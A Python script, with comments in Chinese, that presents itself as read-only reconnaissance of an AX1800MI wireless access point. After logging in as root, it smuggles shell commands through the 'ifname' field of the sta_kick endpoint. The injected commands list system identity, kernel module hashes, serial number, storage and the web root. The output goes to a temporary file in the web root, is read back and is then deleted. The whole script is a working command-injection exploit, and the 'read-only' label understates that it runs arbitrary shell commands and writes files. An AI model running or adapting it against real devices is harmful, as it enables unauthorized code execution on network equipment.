"""192.0.2.119（AX1800MI，devname AP-12）只读侦察：身份、固件、原厂模块指纹、接口与空间。

只做读操作。命令集合固定写在脚本里，不接受任何外部参数；输出经 web 根目录的一次性
证明文件回读，读完立即删除。密码从环境变量 JK_AP_PASSWORD 读取。
"""
import base64
import hashlib
import http.cookiejar
import json
import os
import re
import secrets
import sys
import urllib.parse
import urllib.request

TARGET = "192.0.2.119"
MODEL = "AX1800MI"
API = "/cgi-bin/api/admin/"
ROUTES = {"oeminfo", "getrandom", "sysauth", "status/overview?status=1", "network/sta_kick"}
PROOF_RE = re.compile(r"/rssi5119-proof-[a-f0-9]{32}\.txt")


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args):
        raise ValueError("目标设备意外重定向")


class Unit:
    def __init__(self, host):
        if host != TARGET:
            raise ValueError("目标地址错误")
        self.host = host
        self.client = urllib.request.build_opener(
            urllib.request.ProxyHandler({}), NoRedirect(),
            urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.client.addheaders = [("User-Agent", "JIKE-rssi5119-probe/1")]

    def call(self, path, form=None, raw=False):
        allowed = (path.startswith(API) and path[len(API):] in ROUTES) or PROOF_RE.fullmatch(path)
        if not allowed:
            raise ValueError("非预期接口")
        body = None if form is None else urllib.parse.urlencode(form).encode()
        with self.client.open("http://" + self.host + path, body, timeout=8) as r:
            data = r.read(2 ** 22 + 1)
        if len(data) > 2 ** 22:
            raise ValueError("响应过大")
        return data if raw else json.loads(data)

    def login(self, password):
        def md5(v):
            return hashlib.md5(v.encode()).hexdigest()
        oem = self.call(API + "oeminfo")
        print("oeminfo model =", oem.get("model"), "/ model_old =", oem.get("model_old"),
              "/ devname =", oem.get("devname"), flush=True)
        nonce = self.call(API + "getrandom")["random"]
        result = self.call(API + "sysauth", {"username": "root", "password": md5(nonce + password)})
        if str(result.get("ret")) != "1":
            raise ValueError("管理登录失败：" + str(result.get("msg")))
        print("sysauth OK", flush=True)
        overview = self.call(API + "status/overview?status=1")
        lan = overview.get("lan", {})
        print("model=%s version=%s ip=%s mac=%s" % (overview.get("model"), overview.get("version"),
                                                    lan.get("ipaddr"), lan.get("mac")), flush=True)
        return overview


INVENTORY = """
id
uname -a
cat /proc/version
echo --VERSION-FILES--
for f in /etc/*version* /etc/*release* /etc/product_info /tmp/product_info; do [ -f "$f" ] && { echo "== $f"; head -c 400 "$f"; echo; }; done
echo --MODULES--
ls -l /rom/lib/modules/ 2>/dev/null
ls -l /lib/modules/ 2>/dev/null
for m in /rom/lib/modules/*/umac.ko; do [ -f "$m" ] && { echo "STOCK $m"; sha256sum "$m"; }; done
ls -l /lib/modules/*/umac.ko 2>/dev/null
echo --RADIO--
iw dev 2>/dev/null | head -60
echo --BRIF--
ls /sys/class/net/br-lan/brif 2>/dev/null
echo --SYSFS--
cat /sys/devices/soc0/serial_number 2>/dev/null
cat /proc/sys/kernel/random/boot_id
echo --STORAGE--
df -k /overlay /tmp /www 2>/dev/null
free 2>/dev/null | head -3
echo --WWWROOT--
ls -ld /tmp/www /www 2>/dev/null
ls /tmp/www 2>/dev/null | head -20
echo --LUA--
which lua lua5.1 uci 2>/dev/null
lua -v 2>&1 | head -2
echo --APIDIR--
ls -l /tmp/lua_api/ 2>/dev/null | head -20
sha256sum /tmp/lua_api/api_network.lua 2>/dev/null
ls -l /tmp/www/template/network/wireless_general.html 2>/dev/null
sha256sum /tmp/www/template/network/wireless_general.html 2>/dev/null
echo --TOOLS--
which iw cfg80211tool losf insmod modprobe sha256sum openssl tar lua 2>/dev/null
echo --UBOX--
logread 2>/dev/null | tail -5
"""


def receipt(ap, action):
    proof = "/rssi5119-proof-" + secrets.token_hex(16) + ".txt"
    path = "/tmp/www" + proof
    try:
        ap.call(API + "network/sta_kick", {
            "mac": "02:00:00:00:00:00",
            "ifname": "rssi_no_iface >/dev/null 2>&1; ( " + action + "\necho PROBE_OK\n) >" + path + " 2>/dev/null; #"})
        raw = ap.call(proof, raw=True).decode("utf-8", "replace").strip().splitlines()
        if not raw or raw[-1] != "PROBE_OK":
            raise ValueError("设备无回显（传输通道不可用）：" + str(raw[:3]))
        return "\n".join(raw[:-1])
    finally:
        try:
            ap.call(API + "network/sta_kick", {
                "mac": "02:00:00:00:00:00",
                "ifname": "rssi_no_iface >/dev/null 2>&1; rm -f " + path + "; #"})
        except Exception:
            pass


def main():
    password = os.environ.get("JK_AP_PASSWORD")
    if not password:
        raise SystemExit("请先设置环境变量 JK_AP_PASSWORD")
    ap = Unit(TARGET)
    ap.login(password)
    print("=== 设备侧清点 ===", flush=True)
    print(receipt(ap, INVENTORY), flush=True)


if __name__ == "__main__":
    try:
        main()
    except (OSError, ValueError, KeyError) as exc:
        print("停止：" + str(exc), file=sys.stderr)
        sys.exit(1)
